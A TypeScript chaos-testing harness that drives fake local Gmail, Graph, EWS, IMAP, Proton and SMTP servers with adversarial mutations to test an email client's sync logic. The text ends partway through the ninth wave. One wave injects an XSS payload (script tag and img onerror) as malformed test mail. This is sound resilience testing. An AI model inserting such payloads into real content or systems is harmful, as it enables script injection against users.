/**
 * Separate OS child process that connects to all 5 fake mail servers over their real
 * wire protocols (Gmail REST, IMAP TCP, Proton IMAP TCP, EWS SOAP, Microsoft Graph REST, SMTP TCP)
 * plus the Admin Fault API, executing adversarial mutations designed to break SuiteMail.
 */
import fs from "node:fs";
import net from "node:net";
import { buildMimeMessage, toBase64Url } from "../../src/test/fakeServers/mime";
import type { AttackEvent, ChaosManifest, MailboxSpec } from "./config";

function parseArgs(): { manifestPath: string; durationSec: number; seed: number; waves: Set<number> | null } {
  const args = process.argv.slice(2);
  let manifestPath = "";
  let durationSec = 0;
  let seed = 1337;
  let waves: Set<number> | null = null;
  const parseWaveList = (raw: string): number[] =>
    raw
      .split(",")
      .map((s) => Number(s.trim()))
      .filter((n) => Number.isInteger(n) && n > 0);
  if (process.env.CHAOS_WAVE) {
    const parsed = parseWaveList(process.env.CHAOS_WAVE);
    if (parsed.length > 0) waves = new Set(parsed);
  }
  for (let i = 0; i < args.length; i++) {
    if (args[i] === "--manifest" && args[i + 1]) manifestPath = args[++i]!;
    else if (args[i] === "--duration" && args[i + 1]) durationSec = Number(args[++i]!);
    else if (args[i] === "--seed" && args[i + 1]) seed = Number(args[++i]!);
    else if ((args[i] === "--wave" || args[i] === "--waves") && args[i + 1]) {
      const parsed = parseWaveList(args[++i]!);
      if (parsed.length > 0) waves = new Set(parsed);
    }
  }
  if (!manifestPath) throw new Error("attacker.ts requires --manifest <path>");
  return { manifestPath, durationSec, seed, waves };
}

function emit(ev: Omit<AttackEvent, "timestamp">): void {
  const full: AttackEvent = { timestamp: new Date().toISOString(), ...ev };
  process.stdout.write(JSON.stringify(full) + "\n");
}

async function runImapScript(
  host: string,
  port: number,
  user: string,
  pass: string,
  commands: string[],
): Promise<string[]> {
  return new Promise((resolve, reject) => {
    const socket = net.createConnection({ host, port });
    let buf = "";
    let step = -1;
    const responses: string[] = [];
    const allCmds = [`LOGIN "${user}" "${pass}"`, ...commands, "LOGOUT"];
    const timer = setTimeout(() => {
      socket.destroy();
      reject(new Error(`IMAP attacker script timed out at step ${step}`));
    }, 8000);

    const sendNext = (): void => {
      step++;
      if (step >= allCmds.length) {
        clearTimeout(timer);
        socket.end();
        resolve(responses);
        return;
      }
      const tag = `C${String(step + 1).padStart(3, "0")}`;
      socket.write(`${tag} ${allCmds[step]!}\r\n`);
    };

    socket.on("data", (chunk: Buffer) => {
      buf += chunk.toString("utf8");
      if (step === -1 && buf.includes("\r\n")) {
        buf = "";
        sendNext();
        return;
      }
      if (step >= 0) {
        const tag = `C${String(step + 1).padStart(3, "0")}`;
        if (new RegExp(`^${tag} (OK|NO|BAD)`, "m").test(buf)) {
          responses.push(buf);
          buf = "";
          sendNext();
        }
      }
    });
    socket.on("error", (err) => {
      clearTimeout(timer);
      reject(err);
    });
  });
}

async function sendSmtpMessage(
  host: string,
  port: number,
  user: string,
  pass: string,
  from: string,
  to: string,
  raw: Buffer,
): Promise<void> {
  return new Promise((resolve, reject) => {
    const socket = net.createConnection({ host, port });
    let stage = 0;
    const b64Auth = Buffer.from(`\x00${user}\x00${pass}`, "utf8").toString("base64");
    const timer = setTimeout(() => {
      socket.destroy();
      reject(new Error("SMTP send timeout"));
    }, 5000);

    socket.on("data", (chunk: Buffer) => {
      const text = chunk.toString("utf8");
      if (stage === 0 && text.startsWith("220")) {
        stage = 1;
        socket.write("EHLO chaos.local\r\n");
      } else if (stage === 1 && text.includes("250 ")) {
        stage = 2;
        socket.write(`AUTH PLAIN ${b64Auth}\r\n`);
      } else if (stage === 2 && text.startsWith("235")) {
        stage = 3;
        socket.write(`MAIL FROM:<${from}>\r\n`);
      } else if (stage === 3 && text.startsWith("250")) {
        stage = 4;
        socket.write(`RCPT TO:<${to}>\r\n`);
      } else if (stage === 4 && text.startsWith("250")) {
        stage = 5;
        socket.write("DATA\r\n");
      } else if (stage === 5 && text.startsWith("354")) {
        stage = 6;
        const stuffed = raw.toString("utf8").replace(/^\./gm, "..");
        socket.write(`${stuffed}\r\n.\r\n`);
      } else if (stage === 6 && text.startsWith("250")) {
        stage = 7;
        socket.write("QUIT\r\n");
        clearTimeout(timer);
        socket.end();
        resolve();
      }
    });
    socket.on("error", (err) => {
      clearTimeout(timer);
      reject(err);
    });
  });
}

async function adminFault(adminUrl: string, path: string, payload: Record<string, unknown> = {}): Promise<void> {
  const res = await fetch(`${adminUrl}${path}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload),
  });
  if (!res.ok) {
    throw new Error(`Admin fault ${path} failed: ${res.status} ${await res.text()}`);
  }
}

async function adminFaultJson<T>(adminUrl: string, path: string, payload: Record<string, unknown> = {}): Promise<T> {
  const res = await fetch(`${adminUrl}${path}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload),
  });
  if (!res.ok) {
    throw new Error(`Admin fault ${path} failed: ${res.status} ${await res.text()}`);
  }
  return (await res.json()) as T;
}

async function safeAttack(
  wave: string,
  target: string,
  action: string,
  fn: () => Promise<string | void>,
): Promise<void> {
  try {
    const detail = await fn();
    emit({ wave, target, action, ok: true, ...(detail ? { detail } : {}) });
  } catch (err) {
    emit({ wave, target, action, ok: false, detail: String(err) });
  }
}

async function runWave1CursorInvalidation(manifest: ChaosManifest): Promise<void> {
  const { adminUrl } = manifest.endpoints;
  // First permanently delete an already-synced message from EVERY mailbox, then invalidate cursors
  // so SuiteMail MUST prune the deleted ghost message during full-resync recovery!
  for (const mb of manifest.mailboxes) {
    await safeAttack("wave1-cursor", mb.accountId, "delete-synced-msg-before-cursor-reset", () =>
      adminFault(adminUrl, "/fault/delete-oldest", {
        providerKind: mb.providerKind,
        accountId: mb.accountId,
        email: mb.email,
      }),
    );
    if (mb.providerKind === "gmail") {
      await safeAttack("wave1-cursor", mb.accountId, "expire-gmail-history", () =>
        adminFault(adminUrl, "/fault/gmail/expire-history", { email: mb.email }),
      );
    } else if (mb.providerKind === "msgraph") {
      await safeAttack("wave1-cursor", mb.accountId, "expire-graph-delta", () =>
        adminFault(adminUrl, "/fault/graph/expire-delta", { email: mb.email }),
      );
    } else if (mb.providerKind === "ews") {
      await safeAttack("wave1-cursor", mb.accountId, "expire-ews-syncstate", () =>
        adminFault(adminUrl, "/fault/ews/expire-syncstate", { email: mb.email, folder: "inbox" }),
      );
    } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
      await safeAttack("wave1-cursor", mb.accountId, "bump-imap-uidvalidity", () =>
        adminFault(adminUrl, `/fault/${mb.providerKind}/bump-uidvalidity`, { email: mb.email, mailbox: "INBOX" }),
      );
    }
  }
}

async function runWave2MidSyncMutations(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb: MailboxSpec) => {
      if (mb.providerKind === "gmail") {
        await safeAttack("wave2-races", mb.accountId, "gmail-deliver-modify-trash-delete", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          // Create & immediately delete a label
          const lbl = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ name: `ChaosLabel_${Date.now()}` }),
            })
          ).json()) as { id: string };

          // Insert message, apply label, toggle read/unread rapidly, trash, untrash
          const raw = buildMimeMessage({
            from: "chaos@attacker.test",
            to: [mb.email],
            subject: `Race message for ${mb.accountId}`,
            textBody: "Mid-sync race body",
          });
          const inserted = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ raw: toBase64Url(raw), labelIds: ["INBOX", "UNREAD", lbl.id] }),
            })
          ).json()) as { id: string };

          await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${inserted.id}/modify`, {
            method: "POST",
            headers: auth,
            body: JSON.stringify({ removeLabelIds: ["UNREAD"], addLabelIds: ["STARRED"] }),
          });
          await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${inserted.id}/trash`, {
            method: "POST",
            headers: auth,
          });
          await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels/${lbl.id}`, {
            method: "DELETE",
            headers: auth,
          });
          return `msg=${inserted.id}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave2-races", mb.accountId, "graph-folder-create-move-delete", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const folder = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ displayName: `ChaosFolder_${Date.now()}` }),
            })
          ).json()) as { id: string };

          const draft = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/messages`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({
                subject: `Graph Chaos ${mb.accountId}`,
                body: { contentType: "HTML", content: "<p>Transient graph message</p>" },
                toRecipients: [{ emailAddress: { address: mb.email } }],
              }),
            })
          ).json()) as { id: string };

          const moved = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/messages/${draft.id}/move`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ destinationId: folder.id }),
            })
          ).json()) as { id: string };

          await fetch(`${ep.graphUrl}/v1.0/me/messages/${moved.id}`, {
            method: "PATCH",
            headers: auth,
            body: JSON.stringify({ isRead: false, flag: { flagStatus: "flagged" }, categories: ["Chaos"] }),
          });
          // Rename then delete folder while messages live in it
          await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/${folder.id}`, {
            method: "PATCH",
            headers: auth,
            body: JSON.stringify({ displayName: `Renamed_${Date.now()}` }),
          });
          await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/${folder.id}`, { method: "DELETE", headers: auth });
          return `moved=${moved.id}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave2-races", mb.accountId, "ews-create-update-move-delete", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const createRes = await (
            await soap(
              `<m:CreateItem MessageDisposition="SaveOnly"><m:SavedItemFolderId><t:DistinguishedFolderId Id="inbox"/></m:SavedItemFolderId><m:Items><t:Message><t:Subject>EWS Race ${mb.accountId}</t:Subject><t:Body BodyType="Text">Transient EWS body</t:Body></t:Message></m:Items></m:CreateItem>`,
            )
          ).text();
          const idMatch = createRes.match(/<t:ItemId Id="([^"]+)"/);
          if (idMatch?.[1]) {
            await soap(
              `<m:UpdateItem ConflictResolution="AlwaysOverwrite"><m:ItemChanges><t:ItemChange><t:ItemId Id="${idMatch[1]}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="message:IsRead"/><t:Message><t:IsRead>true</t:IsRead></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
            );
            await soap(
              `<m:MoveItem><m:ToFolderId><t:DistinguishedFolderId Id="archive"/></m:ToFolderId><m:ItemIds><t:ItemId Id="${idMatch[1]}"/></m:ItemIds></m:MoveItem>`,
            );
          }
          return `item=${idMatch?.[1] ?? "none"}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        const smtpPort = mb.providerKind === "imap" ? ep.imapSmtpPort : ep.protonSmtpPort;

        await safeAttack("wave2-races", mb.accountId, "imap-folder-create-rename-delete-flags", async () => {
          const tmpFolder = `ChaosTmp_${Date.now()}`;
          const renamed = `${tmpFolder}_R`;
          await runImapScript(host, port, mb.email, mb.secret, [
            `CREATE "${tmpFolder}"`,
            `RENAME "${tmpFolder}" "${renamed}"`,
            `SELECT INBOX`,
            `UID STORE 1 +FLAGS (\\Flagged \\Seen)`,
            `UID STORE 1 -FLAGS (\\Seen)`,
            `DELETE "${renamed}"`,
          ]);
        });

        await safeAttack("wave2-races", mb.accountId, "smtp-send-live-message", async () => {
          const raw = buildMimeMessage({
            from: mb.email,
            to: [mb.email],
            subject: `SMTP Chaos ${mb.accountId}`,
            textBody: "Delivered through FakeSmtpServer",
          });
          await sendSmtpMessage(host, smtpPort, mb.email, mb.secret, mb.email, mb.email, raw);
        });
      }
    }),
  );
}

async function runWave3PathologicalMime(manifest: ChaosManifest): Promise<void> {
  const { adminUrl } = manifest.endpoints;
  const pathologicalPayloads: Array<{ label: string; raw: Buffer }> = [
    {
      label: "xss-and-empty-subject",
      raw: buildMimeMessage({
        from: 'Evil <xss@attacker.test>',
        to: ["victim@test"],
        subject: "",
        htmlBody: `<script>window.__xssBroken = true; throw new Error("XSS")</script><img src=x onerror="alert(1)"><p>Safe text</p>`,
      }),
    },
    {
      label: "cyclic-jwz-references",
      raw: buildMimeMessage({
        from: "Cycle <cycle@attacker.test>",
        to: ["victim@test"],
        subject: "Cyclic thread references",
        messageId: "<cycle-a@chaos.test>",
        inReplyTo: "<cycle-b@chaos.test>",
        references: ["<cycle-a@chaos.test>", "<cycle-b@chaos.test>", "<cycle-a@chaos.test>"],
        textBody: "Tests JWZ cycle detection",
      }),
    },
    {
      label: "huge-subject-and-zero-byte-attachment",
      raw: buildMimeMessage({
        from: "Huge <huge@attacker.test>",
        to: ["victim@test"],
        subject: "X".repeat(2000),
        textBody: "Zero byte attachment follows",
        attachments: [{ filename: "empty.bin", contentType: "application/octet-stream", content: Buffer.alloc(0) }],
      }),
    },
    {
      label: "malformed-headers-and-invalid-date",
      raw: Buffer.from(
        "From: broken-address-no-at\r\nSubject: =?UTF-8?B?!!!not-valid-base64!!!?=\r\nDate: Not A Real Date 9999\r\nMessage-ID: <dup-id@chaos.test>\r\n\r\nBody with invalid UTF-8 bytes: \xff\xfe\xfd\r\n",
        "binary",
      ),
    },
  ];

  for (const mb of manifest.mailboxes) {
    for (const p of pathologicalPayloads) {
      await safeAttack("wave3-pathological", mb.accountId, `inject-${p.label}`, () =>
        adminFault(adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          rawBase64: p.raw.toString("base64"),
        }),
      );
    }
  }
}

async function runWave4NetworkAndRateLimits(manifest: ChaosManifest): Promise<void> {
  const { adminUrl } = manifest.endpoints;
  await safeAttack("wave4-faults", "gmail", "inject-503-and-subrequest-failures", () =>
    adminFault(adminUrl, "/fault/gmail/transient", { failResponses: 2, failSubrequests: 3, status: 503 }),
  );
  await safeAttack("wave4-faults", "msgraph", "inject-429-rate-limit", () =>
    adminFault(adminUrl, "/fault/graph/rate-limit", { count: 2, retryAfterSeconds: 1 }),
  );
  await safeAttack("wave4-faults", "ews", "inject-503-soap-fault", () =>
    adminFault(adminUrl, "/fault/ews/transient", { count: 2, status: 503 }),
  );
  await safeAttack("wave4-faults", "imap", "drop-active-tcp-connections", () =>
    adminFault(adminUrl, "/fault/imap/drop-connections", {}),
  );
  await safeAttack("wave4-faults", "proton", "drop-active-tcp-connections", () =>
    adminFault(adminUrl, "/fault/proton/drop-connections", {}),
  );
}

async function runWave5CrossMailboxBurst(manifest: ChaosManifest): Promise<void> {
  const { adminUrl } = manifest.endpoints;
  await Promise.all(
    manifest.mailboxes.map((mb) =>
      safeAttack("wave5-burst", mb.accountId, "deliver-burst-10-messages", () =>
        adminFault(adminUrl, "/fault/burst", {
          providerKind: mb.providerKind,
          email: mb.email,
          count: 10,
        }),
      ),
    ),
  );
}

async function runWave6NewFolderDelivery(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const folderName = `DynamicFolder_${mb.accountId}`;
      if (mb.providerKind === "msgraph") {
        await safeAttack("wave6-new-folder", mb.accountId, "graph-new-folder-plus-message", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const folder = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ displayName: folderName }),
            })
          ).json()) as { id: string };
          await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/${folder.id}/messages`, {
            method: "POST",
            headers: auth,
            body: JSON.stringify({
              subject: `Dynamic Graph Folder Msg ${mb.accountId}`,
              body: { contentType: "Text", content: "Created in brand new folder" },
              toRecipients: [{ emailAddress: { address: mb.email } }],
            }),
          });
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        await safeAttack("wave6-new-folder", mb.accountId, "imap-new-folder-plus-append", async () => {
          await runImapScript(host, port, mb.email, mb.secret, [`CREATE "${folderName}"`]);
          await adminFault(ep.adminUrl, "/fault/burst", {
            providerKind: mb.providerKind,
            email: mb.email,
            mailbox: folderName,
            count: 2,
          });
        });
      }
    }),
  );
}

/**
 * Wave 7: Permanently delete / EXPUNGE an already-synced thread over each server's
 * real wire protocol WITHOUT invalidating any sync cursor (no Gmail historyId expiry,
 * no Graph 410 delta expiry, no EWS SyncState expiry, no IMAP/Proton UIDVALIDITY bump).
 *
 * Tests whether SuiteMail's incremental/delta sync prunes server-side expunged messages
 * (e.g. deleted from another mail client or webmail) instead of leaving permanent ghosts.
 */
async function runWave7ExpungeWithoutCursorReset(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const targetTopic = "Customer Escalation: Sync Latency";

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const targetSubject = `${targetTopic} [${mb.accountId}]`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave7-expunge-no-reset", mb.accountId, "gmail-delete-without-history-reset", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(targetTopic)}`, {
              headers: auth,
            })
          ).json()) as { messages?: Array<{ id: string }> };
          const ids = (listRes.messages ?? []).map((m) => m.id);
          for (const id of ids) {
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}`, {
              method: "DELETE",
              headers: auth,
            });
          }
          if (ids.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-deleted", {
              accountId: mb.accountId,
              subject: targetSubject,
            });
          }
          return `deleted=${ids.length}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave7-expunge-no-reset", mb.accountId, "graph-delete-without-delta-reset", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const matching = (listRes.value ?? []).filter((m) => (m.subject ?? "").includes(targetTopic));
          for (const m of matching) {
            await fetch(`${ep.graphUrl}/v1.0/me/messages/${m.id}`, {
              method: "DELETE",
              headers: auth,
            });
          }
          if (matching.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-deleted", {
              accountId: mb.accountId,
              subject: targetSubject,
            });
          }
          return `deleted=${matching.length}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave7-expunge-no-reset", mb.accountId, "ews-harddelete-without-syncstate-reset", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/><t:DistinguishedFolderId Id="sentitems"/></m:ParentFolderIds></m:FindItem>`,
            )
          ).text();

          const itemIds: string[] = [];
          const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
          for (const match of findXml.matchAll(msgRegex)) {
            const block = match[0];
            if (!block.includes(targetTopic)) continue;
            const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
            if (idMatch?.[1]) itemIds.push(idMatch[1]);
          }

          if (itemIds.length > 0) {
            const idsXml = itemIds.map((id) => `<t:ItemId Id="${id}"/>`).join("");
            await soap(`<m:DeleteItem DeleteType="HardDelete"><m:ItemIds>${idsXml}</m:ItemIds></m:DeleteItem>`);
            await adminFault(ep.adminUrl, "/fault/record-deleted", {
              accountId: mb.accountId,
              subject: targetSubject,
            });
          }
          return `deleted=${itemIds.length}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        const folders = mb.providerKind === "proton" ? ["INBOX", "Sent", "All Mail"] : ["INBOX", "Sent"];

        await safeAttack("wave7-expunge-no-reset", mb.accountId, "imap-expunge-without-uidvalidity-bump", async () => {
          let totalExpunged = 0;
          for (const folder of folders) {
            const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
              `SELECT "${folder}"`,
              `UID SEARCH SUBJECT "${targetTopic}"`,
            ]);
            const searchReply = searchRes[2] ?? "";
            const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
            const uids = match?.[1]
              ? match[1]
                  .trim()
                  .split(/\s+/)
                  .filter((u) => /^\d+$/.test(u))
              : [];
            if (uids.length > 0) {
              await runImapScript(host, port, mb.email, mb.secret, [
                `SELECT "${folder}"`,
                `UID STORE ${uids.join(",")} +FLAGS (\\Deleted)`,
                `EXPUNGE`,
              ]);
              totalExpunged += uids.length;
            }
          }
          if (totalExpunged > 0) {
            await adminFault(ep.adminUrl, "/fault/record-deleted", {
              accountId: mb.accountId,
              subject: targetSubject,
            });
          }
          return `expunged=${totalExpunged}`;
        });
      }
    }),
  );
}

/**
 * Wave 8: Server-side read/unread and starred/flagged mutations on ALREADY-SYNCED messages
 * over each server's real wire protocol WITHOUT invalidating any sync cursor.
 *
 * Targets the seeded "Offsite Travel Itinerary [<accountId>]" message in INBOX (initially
 * read=true, starred=false) and flips it to read=false + starred=true on every mailbox.
 * Tests whether SuiteMail's incremental/delta sync propagates external flag changes (e.g.
 * from a phone or webmail) into both `messages` and `threads` in SQLite.
 */
async function runWave8ServerSideFlagMutations(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const targetTopic = "Offsite Travel Itinerary";

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const targetSubject = `${targetTopic} [${mb.accountId}]`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave8-flag-sync", mb.accountId, "gmail-server-side-unread-and-star", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(targetTopic)}`, {
              headers: auth,
            })
          ).json()) as { messages?: Array<{ id: string }> };
          const ids = (listRes.messages ?? []).map((m) => m.id);
          for (const id of ids) {
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}/modify`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ addLabelIds: ["UNREAD", "STARRED"] }),
            });
          }
          if (ids.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-flag-expectation", {
              accountId: mb.accountId,
              subject: targetSubject,
              isRead: false,
              isStarred: true,
            });
          }
          return `modified=${ids.length}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave8-flag-sync", mb.accountId, "graph-server-side-unread-and-flag", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const matching = (listRes.value ?? []).filter((m) => (m.subject ?? "").trim() === targetSubject);
          for (const m of matching) {
            await fetch(`${ep.graphUrl}/v1.0/me/messages/${m.id}`, {
              method: "PATCH",
              headers: auth,
              body: JSON.stringify({ isRead: false, flag: { flagStatus: "flagged" } }),
            });
          }
          if (matching.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-flag-expectation", {
              accountId: mb.accountId,
              subject: targetSubject,
              isRead: false,
              isStarred: true,
            });
          }
          return `modified=${matching.length}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave8-flag-sync", mb.accountId, "ews-server-side-unread-and-flag", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds></m:FindItem>`,
            )
          ).text();

          const itemIds: string[] = [];
          const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
          for (const match of findXml.matchAll(msgRegex)) {
            const block = match[0];
            if (!block.includes(`<t:Subject>${targetSubject}</t:Subject>`)) continue;
            const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
            if (idMatch?.[1]) itemIds.push(idMatch[1]);
          }

          for (const id of itemIds) {
            await soap(
              `<m:UpdateItem ConflictResolution="AlwaysOverwrite"><m:ItemChanges><t:ItemChange><t:ItemId Id="${id}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="message:IsRead"/><t:Message><t:IsRead>false</t:IsRead></t:Message></t:SetItemField><t:SetItemField><t:FieldURI FieldURI="item:Flag"/><t:Message><t:Flag><t:FlagStatus>Flagged</t:FlagStatus></t:Flag></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
            );
          }
          if (itemIds.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-flag-expectation", {
              accountId: mb.accountId,
              subject: targetSubject,
              isRead: false,
              isStarred: true,
            });
          }
          return `modified=${itemIds.length}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

        await safeAttack("wave8-flag-sync", mb.accountId, "imap-server-side-unread-and-flagged", async () => {
          const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
            `SELECT "INBOX"`,
            `UID SEARCH SUBJECT "${targetTopic}"`,
          ]);
          const searchReply = searchRes[2] ?? "";
          const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
          const uids = match?.[1]
            ? match[1]
                .trim()
                .split(/\s+/)
                .filter((u) => /^\d+$/.test(u))
            : [];
          if (uids.length > 0) {
            await runImapScript(host, port, mb.email, mb.secret, [
              `SELECT "INBOX"`,
              `UID STORE ${uids.join(",")} -FLAGS (\\Seen)`,
              `UID STORE ${uids.join(",")} +FLAGS (\\Flagged)`,
            ]);
            await adminFault(ep.adminUrl, "/fault/record-flag-expectation", {
              accountId: mb.accountId,
              subject: targetSubject,
              isRead: false,
              isStarred: true,
            });
          }
          return `modified=${uids.length}`;
        });
      }
    }),
  );
}

/**
 * Wave 9: Delete an already-synced custom folder/label (seeded before initial sync with
 * a live message inside it) over each server's real wire protocol.
 *
 * Tests whether SuiteMail's sync prunes deleted server folders/labels from `labels`,
 * `thread_labels`, `folder_sync_state` (IMAP/Proton), and `messages` (folder-based
 * providers: IMAP, Proton, Graph, EWS) instead of leaving permanent ghosts.
 */
async function runWave9ServerSideFolderDeletion(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const folderName = `DoomedFolder_${mb.accountId}`;
      const messageSubject = `Doomed Folder Msg [${mb.accountId}]`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave9-folder-delete", mb.accountId, "gmail-delete-synced-label", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels`, { headers: auth })
          ).json()) as { labels?: Array<{ id: string; name: string }> };
          const target = (listRes.labels ?? []).find((l) => l.name === folderName);
          if (!target) return "not-found";
          const delRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels/${encodeURIComponent(target.id)}`, {
            method: "DELETE",
            headers: auth,
          });
          if (!delRes.ok) throw new Error(`DELETE label failed: HTTP ${delRes.status}`);
          // On Gmail, deleting a label removes the label from labels & thread_labels (message remains in INBOX/All Mail)
          await adminFault(ep.adminUrl, "/fault/record-deleted-folder", {
            accountId: mb.accountId,
            folderName,
